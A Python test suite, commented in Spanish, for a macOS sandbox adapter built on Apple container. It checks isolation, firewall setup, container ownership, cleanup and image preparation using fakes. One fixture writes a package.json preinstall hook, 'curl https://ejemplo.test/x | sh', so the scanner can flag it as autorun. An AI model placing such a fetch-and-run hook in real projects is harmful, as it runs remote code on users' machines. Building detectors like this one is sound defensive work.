"""El adaptador de Apple container y la comprobación de aislamiento, con un doble en memoria.

Todo simulado: sin red, sin DNS, sin motores reales, sin instalar ni arrancar nada, sin ejecutar nada.
Se comprueba que la VM es privada (nunca se toca un contenedor ajeno), que las órdenes copian lo
probado el 2026-12-28, que el aislamiento se demuestra antes de exponer datos y se vuelve a comprobar
si cambia la configuración, y que la retirada borra los datos y no solo la máquina.
"""
import ast
import json
import os
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src/repos"))
sys.path.insert(0, str(Path(__file__).resolve().parent))

import proxy
from engine import Capabilities, Machine, Proof, Receipt
from guest.isolation import Probes, Result, verify_isolation
from image import Image
from protocol import Run

import apple_container
from apple_container import (
    AppleContainer, CREATE_FLAGS, INSTALL_MEMORY_GB, READ_MEMORY_GB, Resources, Unusable, network_name,
    run_command)

TIP_IMAGE = Image("arm64", "1.0.0", "f" * 64)


def a_run(install=False):
    budgets = {"read_bytes": 1_000_000_000}
    if install:
        budgets["install_bytes"] = 2_000_000_000
    return Run("sandbox", time.monotonic() + 1000.0, budgets, lambda: False)


def a_gateway():
    run = a_run()
    peer = proxy.Peer(run)
    network = proxy.Network(lambda name: ("93.184.216.34",),
                            lambda ip, port: (lambda: None),
                            lambda: None)
    return proxy.serve(run, peer, network)


def all_ok():
    good = Result(True, True)
    return Probes(good, good, good, good, good, good, good, good, good, good, good, good)


class FakeBackend:
    """Doble en memoria de Apple container: versión, recursos, contenedores, cortafuegos y comprobaciones."""

    def __init__(self, version="1.8.0", resources=None):
        self._version = version
        self.resources_value = resources or Resources(8192, 50, 32768)
        self.created = []        # (nombre, orden, imagen, token)
        self.data = set()        # contenedores que existen
        self.leave_data = False  # modela un `container rm` que no retira los datos
        self.firewalls = []      # contenedores a los que se aplicó el cortafuegos
        self.firewall_ok = True
        self.probes = {}         # máquina -> Probes (o callable)
        self.default_probes = all_ok()
        self.destroyed = []      # (máquina, with_data)
        self.destroy_receipt = Receipt(True)
        self.stopped = []
        self.transport_obj = object()
        self.labels = {}         # contenedor -> token de la etiqueta
        self.label_calls = []    # máquinas cuyo label se pidió (marca un acceso al motor)

    def version(self):
        return self._version

    def resources(self):
        return self.resources_value

    def create(self, name, command, image, token):
        self.created.append((name, command, image, token))
        self.data.add(name)
        self.labels[name] = token
        return Machine(name)

    def apply_firewall(self, machine):
        self.firewalls.append(machine.id)
        return self.firewall_ok

    def probe(self, machine):
        value = self.probes.get(machine.id, self.default_probes)
        return value() if callable(value) else value

    def transport(self, machine):
        return self.transport_obj

    def stop(self, machine):
        self.stopped.append(machine.id)

    def exists(self, machine):
        return machine.id in self.data

    def destroy(self, machine, with_data):
        self.destroyed.append((machine.id, with_data))
        if machine.id not in self.data:
            return Receipt(False)
        if with_data and not self.leave_data:
            self.data.discard(machine.id)
            self.labels.pop(machine.id, None)
        return self.destroy_receipt

    def data_absent(self, machine):
        return machine.id not in self.data

    def label(self, machine):
        self.label_calls.append(machine.id)
        return self.labels.get(machine.id, "")


class AppleCase(unittest.TestCase):
    def setUp(self):
        self.root = tempfile.mkdtemp()
        self.registry = os.path.join(self.root, "registry")

    def tearDown(self):
        shutil.rmtree(self.root, ignore_errors=True)

    def adapter(self, backend=None):
        return AppleContainer(backend or FakeBackend(), self.registry)


class NamePrivacy(AppleCase):
    def test_container_is_private(self):
        # Un contenedor ajeno ya existe: crear el nuestro no debe tocarlo.
        backend = FakeBackend()
        backend.data.add("ajeno")  # ya activo
        engine = self.adapter(backend)
        machine = engine.create(a_run(), TIP_IMAGE)
        self.assertTrue(machine.id.startswith("mac-code-guard-"))
        self.assertNotEqual(machine.id, "ajeno")
        self.assertTrue(all(name != "ajeno" for name, _, _, _ in backend.created))

    def test_flags_match_experiment(self):
        # Las órdenes probadas el 2026-12-28, con la memoria de lectura.
        name = "mac-code-guard-" + "a" * 32
        self.assertEqual(run_command(name, READ_MEMORY_GB), (
            "--name", name, "--network", network_name(name), "--memory", "2g", *CREATE_FLAGS))
        # Sin carpetas de la Mac, sin ssh, sin privilegios para el código, y NET_ADMIN para el cortafuegos.
        for flag, value in (("--cap-add", "NET_ADMIN"), ("--user", "1000:1000"), ("--read-only", None)):
            self.assertIn(flag, CREATE_FLAGS)
            if value is not None:
                self.assertEqual(CREATE_FLAGS[CREATE_FLAGS.index(flag) + 1], value)

    def test_install_reserves_memory_from_start(self):
        backend = FakeBackend()
        self.adapter(backend).create(a_run(install=True), TIP_IMAGE)
        _, command, _, _ = backend.created[-1]
        self.assertEqual(command[command.index("--memory") + 1], f"{INSTALL_MEMORY_GB}g")


class VersionCheck(AppleCase):
    def test_version_insufficient(self):
        with self.assertRaises(Unusable):
            self.adapter(FakeBackend(version="1.7.0")).probe()

    def test_version_absent(self):
        with self.assertRaises(Unusable):
            self.adapter(FakeBackend(version="")).probe()

    def test_later_version_that_fails_the_check(self):
        backend = FakeBackend(version="1.9.0")
        engine = self.adapter(backend)
        self.assertEqual(engine.probe(), Capabilities(True))
        backend.firewall_ok = False
        machine = engine.create(a_run(), TIP_IMAGE)
        self.assertFalse(engine.isolate(machine, a_gateway()).isolated)


class CreateCommand(AppleCase):
    def test_read_uses_two_gigabytes(self):
        backend = FakeBackend()
        self.adapter(backend).create(a_run(), TIP_IMAGE)
        name, command, _, _ = backend.created[-1]
        self.assertEqual(command, run_command(name, READ_MEMORY_GB))

    def test_insufficient_resources_refused(self):
        backend = FakeBackend(resources=Resources(256, 50, 32768))
        with self.assertRaises(Unusable):
            self.adapter(backend).create(a_run(), TIP_IMAGE)

    def test_install_quarter_of_mac_refused(self):
        backend = FakeBackend(resources=Resources(8192, 50, 8192))
        with self.assertRaises(Unusable):
            self.adapter(backend).create(a_run(install=True), TIP_IMAGE)

    def test_install_allows_two_gigabytes_free(self):
        backend = FakeBackend(resources=Resources(3072, 50, 16384))
        self.adapter(backend).create(a_run(install=True), TIP_IMAGE)

    def test_insufficient_resources_says_the_numbers(self):
        backend = FakeBackend(resources=Resources(256, 50, 16384))
        with self.assertRaises(Unusable) as caught:
            self.adapter(backend).create(a_run(install=True), TIP_IMAGE)
        self.assertIn("256 MB", str(caught.exception))
        self.assertIn("512 MB", str(caught.exception))

    def test_host_commands_do_not_depend_on_path(self):
        with mock.patch.object(apple_container, "_run") as run:
            run.side_effect = [
                (0, "17179869184\n", ""),
                (0, "Mach Virtual Memory Statistics: (page size of 16384 bytes)\nPages free: 1.\n", ""),
            ]
            free, total = apple_container._memory_mb()
        self.assertEqual([call.args[0][0] for call in run.call_args_list], ["/usr/sbin/sysctl", "/usr/bin/vm_stat"])
        self.assertEqual(total, 16384)
        self.assertEqual(free, 0)


class Isolation(AppleCase):
    def test_isolate_applies_firewall_and_probes(self):
        backend = FakeBackend()
        engine = self.adapter(backend)
        machine = engine.create(a_run(), TIP_IMAGE)
        self.assertTrue(engine.isolate(machine, a_gateway()).isolated)
        self.assertEqual(backend.firewalls, [machine.id])

    def test_firewall_failure_stops(self):
        backend = FakeBackend()
        engine = self.adapter(backend)
        machine = engine.create(a_run(), TIP_IMAGE)
        backend.firewall_ok = False
        self.assertFalse(engine.isolate(machine, a_gateway()).isolated)

    def test_contradictory_probe_stops(self):
        backend = FakeBackend()
        engine = self.adapter(backend)
        machine = engine.create(a_run(), TIP_IMAGE)
        contradicting = all_ok()._replace(mac=Result(False, True))
        backend.probes[machine.id] = contradicting
        self.assertFalse(engine.isolate(machine, a_gateway()).isolated)

    def test_verify_isolation_positive_control(self):
        self.assertTrue(verify_isolation(Machine("m"), a_gateway(), probe=lambda m: all_ok()).isolated)

    def test_verify_isolation_dead_gateway(self):
        run = Run("sandbox", time.monotonic() - 1.0, {"read_bytes": 1_000_000_000}, lambda: False)
        peer = proxy.Peer(run)
        gateway = proxy.serve(run, peer, proxy.Network(lambda n: ("93.184.216.34",),
                                                       lambda ip, port: (lambda: None),
                                                       lambda: None))
        self.assertFalse(verify_isolation(Machine("m"), gateway, probe=lambda m: all_ok()).isolated)

    def test_verify_isolation_absent_probe(self):
        missing = all_ok()._replace(proxy=Result(True, False))
        proof = verify_isolation(Machine("m"), a_gateway(), probe=lambda m: missing)
        self.assertFalse(proof.isolated)


class Ownership(AppleCase):
    def test_inspect_identity_and_label(self):
        backend = FakeBackend()
        engine = self.adapter(backend)
        machine = engine.create(a_run(), TIP_IMAGE)
        ownership = engine.inspect(machine.id)
        self.assertTrue(ownership.mine)
        self.assertEqual(ownership.identity, machine.id)

    def test_prefix_is_not_enough(self):
        backend = FakeBackend()
        engine = self.adapter(backend)
        machine = engine.create(a_run(), TIP_IMAGE)
        self.assertFalse(engine.inspect(machine.id + "-falsa").mine)

    def test_foreign_machine_is_not_claimed(self):
        self.assertFalse(self.adapter().inspect("maquina-ajena").mine)

    def test_inspect_rejects_foreign_shape_without_touching_disk(self):
        backend = FakeBackend()
        engine = self.adapter(backend)
        os.makedirs(self.registry, exist_ok=True)
        bad = "mac-code-guard-" + "g" * 32  # no es un nombre del guard (no hex)
        with open(os.path.join(self.registry, bad), "w") as stream:
            stream.write("f" * 32)
        for name in ("../../etc/passwd", "mac-code-guard-../x", bad, "mac-code-guard-" + "a" * 31):
            self.assertFalse(engine.inspect(name).mine)
        self.assertEqual(backend.label_calls, [])

    def test_tampered_label_is_not_claimed(self):
        backend = FakeBackend()
        engine = self.adapter(backend)
        machine = engine.create(a_run(), TIP_IMAGE)
        backend.labels[machine.id] = "otro"
        self.assertFalse(engine.inspect(machine.id).mine)


class CleanupAndReclaim(AppleCase):
    def test_destroy_removes_data_not_only_machine(self):
        backend = FakeBackend()
        engine = self.adapter(backend)
        machine = engine.create(a_run(), TIP_IMAGE)
        self.assertTrue(engine.destroy(machine).destroyed)
        self.assertIn((machine.id, True), backend.destroyed)
        self.assertTrue(backend.data_absent(machine))
        self.assertFalse(engine.inspect(machine.id).mine)

    def test_data_left_keeps_the_debt(self):
        backend = FakeBackend()
        backend.leave_data = True
        engine = self.adapter(backend)
        machine = engine.create(a_run(), TIP_IMAGE)
        self.assertFalse(engine.destroy(machine).destroyed)
        self.assertTrue(engine.inspect(machine.id).mine)

    def test_create_reclaims_its_orphan(self):
        first = FakeBackend()
        machine = self.adapter(first).create(a_run(), TIP_IMAGE)
        second = FakeBackend()
        second.data = set(first.data)
        second.labels = dict(first.labels)
        engine = self.adapter(second)
        engine.create(a_run(), TIP_IMAGE)
        self.assertIn((machine.id, True), second.destroyed)
        self.assertFalse(engine.inspect(machine.id).mine)

    def test_reclaim_entry_without_vm(self):
        backend = FakeBackend()
        engine = self.adapter(backend)
        os.makedirs(self.registry, exist_ok=True)
        orphan = "mac-code-guard-" + "a" * 32
        with open(os.path.join(self.registry, orphan), "w") as stream:
            stream.write("f" * 32)
        machine = engine.create(a_run(), TIP_IMAGE)
        self.assertFalse(engine.inspect(orphan).mine)
        self.assertTrue(engine.inspect(machine.id).mine)
        self.assertNotIn((orphan, True), backend.destroyed)

    def test_cancel_stops_without_destroying(self):
        backend = FakeBackend()
        engine = self.adapter(backend)
        machine = engine.create(a_run(), TIP_IMAGE)
        engine.cancel(machine)
        self.assertEqual(backend.stopped, [machine.id])
        self.assertNotIn((machine.id, True), backend.destroyed)

    def test_transport_is_exclusive(self):
        backend = FakeBackend()
        engine = self.adapter(backend)
        machine = engine.create(a_run(), TIP_IMAGE)
        self.assertIs(engine.transport(machine), backend.transport_obj)


class ConfigChange(AppleCase):
    def test_recheck_after_config_change(self):
        backend = FakeBackend()
        engine = self.adapter(backend)
        first = engine.create(a_run(), TIP_IMAGE)
        self.assertTrue(engine.isolate(first, a_gateway()).isolated)
        self.assertTrue(engine.destroy(first).destroyed)

        backend.firewall_ok = False
        second = engine.create(a_run(), TIP_IMAGE)
        self.assertFalse(engine.isolate(second, a_gateway()).isolated)
        self.assertTrue(engine.destroy(second).destroyed)

        backend.firewall_ok = True
        third = engine.create(a_run(), TIP_IMAGE)
        self.assertTrue(engine.isolate(third, a_gateway()).isolated)
        self.assertTrue(engine.destroy(third).destroyed)


class NoForeignContainer(AppleCase):
    def test_no_changes_to_foreign_containers(self):
        backend = FakeBackend()
        backend.data.add("ajeno")
        engine = self.adapter(backend)
        machine = engine.create(a_run(), TIP_IMAGE)
        engine.destroy(machine)
        self.assertIn("ajeno", backend.data)
        self.assertTrue(all(name != "ajeno" for name, _, _, _ in backend.created))


class Preparation(unittest.TestCase):
    def test_stage_context_has_only_what_the_image_uses(self):
        context = apple_container.stage_context()
        self.addCleanup(shutil.rmtree, context, True)
        found = {one.relative_to(Path(context) / "src").as_posix() for one in Path(context).rglob("*") if one.is_file()}
        lists = {"repos/data/" + name for name in apple_container.lists_store.LISTS}
        self.assertEqual(found, {"repos/sandbox/Containerfile", *apple_container.GUEST_FILES, *lists})

    def test_guest_files_are_what_the_guest_programs_import(self):
        source = Path(__file__).resolve().parents[1] / "src"
        found = set()
        pending = ["repos/reader.py", "repos/guest/observer.py", "repos/guest/installed.py"]
        while pending:
            name = pending.pop()
            if name in found:
                continue
            found.add(name)
            for node in ast.walk(ast.parse((source / name).read_text("utf-8"))):
                modules = ([one.name for one in node.names] if isinstance(node, ast.Import)
                           else [node.module or ""] if isinstance(node, ast.ImportFrom) else [])
                for module in modules:
                    path = module.replace(".", "/") + ".py"
                    pending += [folder + "/" + path for folder in ("repos", "lib", "npm-guard")
                                if module and (source / folder / path).is_file()][:1]
        self.assertEqual(sorted(apple_container.GUEST_FILES), sorted(found))

    def test_the_reader_runs_with_only_the_staged_files(self):
        context = apple_container.stage_context()
        self.addCleanup(shutil.rmtree, context, True)
        project = tempfile.mkdtemp(prefix="mcg-project-")
        self.addCleanup(shutil.rmtree, project, True)
        (Path(project) / "package.json").write_text(
            '{"scripts": {"preinstall": "curl https://ejemplo.test/x | sh"}}', "utf-8")
        indicators = Path(__file__).resolve().parents[1] / "src/lib/indicators.zsh"
        env = {"PATH": "/usr/bin:/bin", **apple_container.indicators_env(indicators.read_text("utf-8"))}
        done = subprocess.run(
            [sys.executable, "-I", "-B", os.path.join(context, "src/repos/reader.py"), project],
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, timeout=60)
        self.assertEqual((done.returncode, done.stderr), (0, b""))
        self.assertIn(b"autorun", done.stdout)

    def test_stage_context_copies_the_effective_lists(self):
        import apple_container
        import domains
        folder = tempfile.mkdtemp(prefix="mcg-lists-")
        self.addCleanup(shutil.rmtree, folder, True)
        with open(os.path.join(folder, "known.txt"), "w", encoding="utf-8") as file:
            file.write("solo-actualizado.example\n")
        previous = domains.OVERLAY
        domains.OVERLAY = folder
        self.addCleanup(setattr, domains, "OVERLAY", previous)
        context = apple_container.stage_context()
        try:
            data = Path(context) / "src/repos/data"
            self.assertEqual((data / "known.txt").read_text("utf-8"), "solo-actualizado.example\n")
            self.assertNotIn("moika.tech", (data / "known.txt").read_text("utf-8"))
            factory = Path(__file__).resolve().parents[1] / "src/repos/data"
            for name in ("pass_through.txt", "suffixes.txt", "shared_hosting.txt", "rdap.txt"):
                self.assertEqual((data / name).read_bytes(), (factory / name).read_bytes(), name)
        finally:
            shutil.rmtree(context, ignore_errors=True)

    def test_prepare_builds_only_when_missing(self):
        class Backend:
            _reference = "mac-code-guard-sandbox:1.1.0"

            def __init__(self):
                self.ready = False
                self.built = []

            def image_ready(self, reference):
                return self.ready

            def build_image(self, context):
                self.built.append(os.path.isfile(os.path.join(context, "src/repos/sandbox/Containerfile")))
                self.ready = True
                return True

        backend = Backend()
        registry = tempfile.mkdtemp(prefix="mcg-reg-")
        try:
            engine = AppleContainer(backend, registry)
            said = []
            self.assertTrue(engine.prepare(said.append))
            self.assertEqual(backend.built, [True])
            self.assertEqual(len(said), 2)
            self.assertIn("No se encontró la imagen del sandbox", said[0])
            self.assertIn("Imagen del sandbox lista", said[1])
            self.assertTrue(engine.prepare(said.append))
            self.assertEqual((len(said), len(backend.built)), (2, 1))
        finally:
            shutil.rmtree(registry, ignore_errors=True)

    def test_prepare_says_when_the_image_failed(self):
        class Backend:
            _reference = "mac-code-guard-sandbox:1.1.0"

            def image_ready(self, reference):
                return False

            def build_image(self, context):
                return False

        backend = Backend()
        registry = tempfile.mkdtemp(prefix="mcg-reg-")
        self.addCleanup(shutil.rmtree, registry, True)
        engine = AppleContainer(backend, registry)
        said = []
        self.assertFalse(engine.prepare(said.append))
        self.assertIn("No se pudo generar la imagen del sandbox", said[-1])

    def test_prepare_cleans_the_staging_folder_when_cancelled(self):
        built = {}

        class Backend:
            _reference = "mac-code-guard-sandbox:1.1.0"

            def image_ready(self, reference):
                return False

            def build_image(self, context):
                built["context"] = context
                raise KeyboardInterrupt

        backend = Backend()
        registry = tempfile.mkdtemp(prefix="mcg-reg-")
        self.addCleanup(shutil.rmtree, registry, True)
        engine = AppleContainer(backend, registry)
        with self.assertRaises(KeyboardInterrupt):
            engine.prepare(lambda text: None)
        self.assertTrue(built["context"])
        self.assertFalse(os.path.exists(built["context"]))

    def test_prepare_reuses_the_same_reference_when_the_lists_change(self):
        import domains

        class Backend:
            _reference = "mac-code-guard-sandbox:1.1.0"

            def __init__(self):
                self.ready = set()
                self.built = []

            def image_ready(self, reference):
                return reference in self.ready

            def build_image(self, context):
                self.built.append(self._reference)
                self.ready.add(self._reference)
                return True

        folder = tempfile.mkdtemp(prefix="mcg-lists-")
        self.addCleanup(shutil.rmtree, folder, True)
        (Path(folder) / "known.txt").write_text("uno.example\n", "utf-8")
        previous = domains.OVERLAY
        domains.OVERLAY = folder
        self.addCleanup(setattr, domains, "OVERLAY", previous)
        backend = Backend()
        registry = tempfile.mkdtemp(prefix="mcg-reg-")
        self.addCleanup(shutil.rmtree, registry, True)
        engine = AppleContainer(backend, registry)
        self.assertTrue(engine.prepare())
        self.assertEqual(backend.built, ["mac-code-guard-sandbox:1.1.0"])
        self.assertTrue(engine.prepare())
        self.assertEqual(len(backend.built), 1)
        (Path(folder) / "known.txt").write_text("dos.example\n", "utf-8")
        self.assertTrue(engine.prepare())
        self.assertEqual(len(backend.built), 1)
        self.assertEqual(AppleContainer.NAME, "Apple container")


class ImageReference(unittest.TestCase):
    """La etiqueta sale de la receta y del código que va dentro de la imagen, y de nada más."""

    def setUp(self):
        self.root = apple_container.stage_context()
        self.addCleanup(shutil.rmtree, self.root, True)
        patch = mock.patch.object(apple_container, "_layout_root", lambda: self.root)
        patch.start()
        self.addCleanup(patch.stop)

    def add(self, name, text="\n# otra línea\n"):
        path = Path(self.root) / "src" / name
        path.parent.mkdir(parents=True, exist_ok=True)
        with open(path, "a", encoding="utf-8") as file:
            file.write(text)

    def test_it_has_a_short_digest(self):
        self.assertRegex(apple_container.image_reference(), r"\Amac-code-guard-sandbox:[0-9a-f]{12}\Z")

    def test_it_changes_with_the_recipe_and_with_each_file_inside(self):
        seen = {apple_container.image_reference()}
        names = ("repos/sandbox/Containerfile", *apple_container.GUEST_FILES)
        for name in names:
            self.add(name)
            seen.add(apple_container.image_reference())
        self.assertEqual(len(seen), len(names) + 1)

    def test_it_does_not_change_with_the_lists_or_with_other_code(self):
        before = apple_container.image_reference()
        for name in ("repos/data/known.txt", "repos/data/suffixes.txt", "repos/presentation.py", "lib/checks.zsh"):
            self.add(name)
        self.assertEqual(apple_container.image_reference(), before)

    def test_it_is_the_same_in_the_repository_and_installed(self):
        before = apple_container.image_reference()
        installed = tempfile.mkdtemp(prefix="mcg-installed-")
        self.addCleanup(shutil.rmtree, installed, True)
        for folder in ("repos", "lib", "npm-guard"):
            shutil.copytree(os.path.join(self.root, "src", folder), os.path.join(installed, folder))
        self.root = installed
        self.assertEqual(apple_container.image_reference(), before)

    def test_without_a_file_there_is_no_reference_and_prepare_says_so(self):
        os.unlink(os.path.join(self.root, "src/repos/signs.py"))
        self.assertEqual(apple_container.image_reference(), "")
        said = []
        with mock.patch.object(apple_container, "_run", return_value=(0, "", "")) as run:
            engine = AppleContainer(apple_container.CLI("", container="/nonexistent/container"), self.root)
            self.assertFalse(engine.prepare(said.append))
        self.assertIn("No se encontró la receta del sandbox en esta instalación.", said)
        self.assertFalse([one for one in run.call_args_list if "build" in one.args[0]])


class FakeContainer:
    """El programa `container`: si su servicio está encendido, si tiene su kernel y qué imágenes tiene."""

    def __init__(self, images=(), running=True, starts=True, builds=True, kernel=True, downloads=True):
        self.images, self.is_running, self.starts, self.builds = list(images), running, starts, builds
        self.kernel, self.downloads = kernel, downloads
        self.calls, self.limits = [], {}

    def __call__(self, words, timeout=120.0, input=None, env=None):
        order = tuple(words[1:])
        self.calls.append(order)
        self.limits[order] = timeout
        if order[:2] == ("system", "status"):
            return (0 if self.is_running else 1), "", ""
        if order[:2] == ("system", "start"):
            self.is_running = self.is_running or self.starts
            if "--enable-kernel-install" in order:
                self.kernel = self.kernel or self.downloads
            # Sin kernel y sin opción, pregunta si lo instala. Nadie contesta: queda encendido y sale con 1.
            return (0 if self.is_running and (self.kernel or "--disable-kernel-install" in order) else 1), "", ""
        if order[:2] == ("system", "stop"):
            self.is_running = False
            return 0, "", ""
        if not self.is_running:
            return 1, "", "XPC connection error"
        if order[:2] == ("image", "inspect"):
            return (0 if order[2] in self.images else 1), "", ""
        if order[:2] == ("image", "list"):
            return 0, "\n".join(self.images) + "\n", ""
        if order[:2] == ("image", "delete"):
            self.images.remove(order[2])
            return 0, "", ""
        if order[:2] == ("system", "df"):
            return 0, json.dumps({"images": {"sizeInBytes": 1_000_000_000 * len(self.images)}}), ""
        if order[0] == "build":
            built = self.builds and self.kernel
            if built:
                self.images.append(order[order.index("-t") + 1])
            return (0 if built else 1), "", ""
        raise AssertionError(order)

    def built(self):
        return [one for one in self.calls if one[0] == "build"]


class Service(unittest.TestCase):
    """Después de reiniciar la Mac, el servicio de Apple container está apagado y la imagen sigue ahí."""

    NOW = "mac-code-guard-sandbox:" + "a" * 12

    def prepare(self, fake, reference=NOW):
        registry = tempfile.mkdtemp(prefix="mcg-reg-")
        self.addCleanup(shutil.rmtree, registry, True)
        said = []
        with mock.patch.object(apple_container, "_run", side_effect=fake):
            cli = apple_container.CLI(reference, container="/nonexistent/container")
            return AppleContainer(cli, registry).prepare(said.append), said

    def test_a_stopped_service_is_started_and_the_image_is_not_built_again(self):
        fake = FakeContainer([self.NOW], running=False)
        ready, said = self.prepare(fake)
        self.assertTrue(ready)
        self.assertEqual(said, ["Apple container está apagado; se enciende ahora."])
        self.assertEqual(fake.built(), [])

    def test_a_running_service_is_not_started_again(self):
        fake = FakeContainer([self.NOW])
        self.assertEqual(self.prepare(fake), (True, []))
        self.assertFalse([one for one in fake.calls if one[:2] == ("system", "start")])

    def test_without_its_kernel_it_is_downloaded_before_the_build(self):
        for running in (False, True):
            with self.subTest(running=running):
                fake = FakeContainer(running=running, kernel=False)
                ready, said = self.prepare(fake)
                self.assertTrue(ready, said)
                install = ("system", "start", "--enable-kernel-install")
                self.assertLess(fake.calls.index(install), fake.calls.index(fake.built()[0]))
                self.assertGreaterEqual(fake.limits[install], 3600)  # son cerca de 700 MB
                self.assertEqual(len([one for one in said if "kernel" in one and "700 MB" in one]), 1)

    def test_with_its_kernel_nothing_is_downloaded(self):
        fake = FakeContainer(running=False)
        ready, said = self.prepare(fake)
        self.assertTrue(ready)
        self.assertNotIn(("system", "start", "--enable-kernel-install"), fake.calls)
        self.assertFalse([one for one in said if "kernel" in one])

    def test_if_the_kernel_is_not_downloaded_it_says_so_and_does_not_build(self):
        fake = FakeContainer(running=False, kernel=False, downloads=False)
        ready, said = self.prepare(fake)
        self.assertFalse(ready)
        self.assertIn("No se pudo descargar el kernel", said[-1])
        self.assertEqual(fake.built(), [])

    def test_if_it_does_not_start_it_says_so_and_does_not_build(self):
        fake = FakeContainer([self.NOW], running=False, starts=False)
        ready, said = self.prepare(fake)
        self.assertFalse(ready)
        self.assertEqual(said[-1], "No se pudo encender Apple container.")
        self.assertEqual(fake.built(), [])

    def test_a_new_image_replaces_the_previous_ones_of_the_guard(self):
        others = ["alpine:3.22", "mcg-sandbox:test", "mac-code-guard-sandbox:prueba", "mi-mac-code-guard-sandbox:1.1.0",
                  "debian@sha256:" + "b" * 64]
        old = ["mac-code-guard-sandbox:1.1.0", "mac-code-guard-sandbox:1.1.0-" + "c" * 16,
               "mac-code-guard-sandbox:" + "d" * 12]
        fake = FakeContainer(others + old)
        self.assertTrue(self.prepare(fake)[0])
        self.assertEqual(fake.images, [*others, self.NOW])

    def test_if_the_build_fails_the_previous_image_stays(self):
        fake = FakeContainer(["mac-code-guard-sandbox:1.1.0"], builds=False)
        self.assertFalse(self.prepare(fake)[0])
        self.assertEqual(fake.images, ["mac-code-guard-sandbox:1.1.0"])

    def test_an_image_chosen_by_hand_does_not_delete_any(self):
        fake = FakeContainer(["mac-code-guard-sandbox:1.1.0"])
        self.assertTrue(self.prepare(fake, "mcg-sandbox:test")[0])
        self.assertEqual(fake.images, ["mac-code-guard-sandbox:1.1.0", "mcg-sandbox:test"])


class Removal(unittest.TestCase):
    """Lo que se borra al desinstalar: las imágenes del guard, y nada más."""

    OURS = ["mac-code-guard-sandbox:1.1.0", "mac-code-guard-sandbox:" + "d" * 12]
    OTHERS = ["alpine:3.22", "mac-code-guard-sandbox:prueba", "debian@sha256:" + "b" * 64]

    def remove(self, fake):
        with mock.patch.object(apple_container, "_run", side_effect=fake):
            return apple_container.CLI("", container="/nonexistent/container").delete_images()

    def test_it_deletes_only_the_images_of_the_guard_and_says_how_much(self):
        fake = FakeContainer(self.OTHERS + self.OURS)
        self.assertEqual(self.remove(fake), (2, 2_000_000_000))
        self.assertEqual(fake.images, self.OTHERS)
        self.assertTrue(fake.is_running)

    def test_a_stopped_service_is_left_as_it_was(self):
        fake = FakeContainer(self.OTHERS + self.OURS, running=False, kernel=False)
        self.assertEqual(self.remove(fake)[0], 2)
        self.assertEqual(fake.images, self.OTHERS)
        self.assertFalse(fake.is_running)
        self.assertNotIn(("system", "start", "--enable-kernel-install"), fake.calls)

    def test_without_images_there_is_nothing_to_delete(self):
        self.assertEqual(self.remove(FakeContainer(self.OTHERS)), (0, 0))

    def test_it_fails_if_it_does_not_start_or_one_stays(self):
        self.assertIsNone(self.remove(FakeContainer(self.OURS, running=False, starts=False)))
        fake = FakeContainer(self.OURS)
        stuck = lambda words, **kw: (1, "", "") if words[1:3] == ["image", "delete"] else fake(words, **kw)
        with mock.patch.object(apple_container, "_run", side_effect=stuck):
            self.assertIsNone(apple_container.CLI("", container="/nonexistent/container").delete_images())


class SandboxInfoImage(unittest.TestCase):
    def apple(self, fake):
        import sandbox_info
        answer = '[{"appName": "container", "version": "1.8.0"}]'

        def run(words, **kwargs):
            # La versión contesta también con el servicio apagado.
            return (0, answer, "") if words[1:3] == ["system", "version"] else fake(words, **kwargs)

        with mock.patch.object(apple_container, "_run", side_effect=run):
            return sandbox_info._apple()

    def test_window_info_says_if_the_service_is_stopped(self):
        fake = FakeContainer([apple_container.image_reference()], running=False)
        found = self.apple(fake)
        self.assertEqual((found["usable"], found["running"], found["imageReady"]), (True, False, False))
        self.assertNotIn(("system", "start"), fake.calls)  # mirar el estado no enciende nada

    def test_window_info_finds_the_image_of_this_code(self):
        found = self.apple(FakeContainer([apple_container.image_reference()]))
        self.assertEqual((found["running"], found["imageReady"]), (True, True))
        found = self.apple(FakeContainer(["mac-code-guard-sandbox:1.1.0"]))
        self.assertEqual((found["running"], found["imageReady"]), (True, False))

    def test_window_info_asks_both_engines_for_the_same_image(self):
        import sandbox_info
        asked = []

        class FakeCLI:
            def __init__(self, reference, version):
                asked.append(reference)
                self.version_value = version

            def version(self):
                return self.version_value

            def running(self):
                return True

            def image_ready(self, reference):
                asked.append(reference)
                return True

        with mock.patch.object(sandbox_info.apple_container, "CLI",
                               side_effect=lambda reference: FakeCLI(reference, "1.8.0")), \
             mock.patch.object(sandbox_info.colima, "CLI",
                               side_effect=lambda reference: FakeCLI(reference, "0.10.3")), \
             mock.patch.object(sandbox_info, "_find", return_value="/opt/homebrew/bin/colima"):
            apple = sandbox_info._apple()
            colima_engine = sandbox_info._colima()
        self.assertEqual(asked, [apple_container.image_reference()] * 4)
        self.assertTrue(apple["imageReady"] and colima_engine["imageReady"])
        self.assertTrue(apple["running"] and colima_engine["running"])


class Ahead(unittest.TestCase):
    def test_archives_run_at_once_and_are_returned_in_order(self):
        import threading
        import apple_container
        from guest.packages import Archive, Entry
        entries = tuple(Entry("npm", "paquete-%d" % number, "1.0.0", False, "registry", "package-lock.json", ())
                        for number in range(4))
        lock = threading.Lock()
        state = {"active": 0, "peak": 0}

        class Tools:
            def pinned(self, program, version, run):
                return True

            def osv(self, entries, run):
                return iter(())

            def official_date(self, entry, run):
                return None

            def archive(self, entry, run):
                with lock:
                    state["active"] += 1
                    state["peak"] = max(state["peak"], state["active"])
                time.sleep(0.05)
                with lock:
                    state["active"] -= 1
                return Archive(entry, True, ())

        run = Run("sandbox", time.monotonic() + 60, {"read_bytes": 1_000_000}, lambda: False)
        ahead = apple_container._Ahead(Tools(), entries, run)
        try:
            for entry in entries:
                archive = ahead.archive(entry, run)
                self.assertEqual(archive.entry, entry)
                self.assertTrue(archive.verified)
            self.assertGreaterEqual(state["peak"], 2)
        finally:
            ahead.close()

    def test_without_code_does_not_archive(self):
        import threading
        import apple_container
        from guest.packages import Archive, Entry
        entries = (Entry("npm", "directo", "1.0.0", True, "registry", "package-lock.json", ()),
                   Entry("npm", "indirecto", "1.0.0", False, "registry", "package-lock.json", ()))
        called = []
        done = threading.Event()

        class Tools:
            def pinned(self, program, version, run):
                return True

            def osv(self, entries, run):
                return iter(())

            def official_date(self, entry, run):
                return None

            def archive(self, entry, run):
                called.append(entry)
                done.set()
                return Archive(entry, True, ())

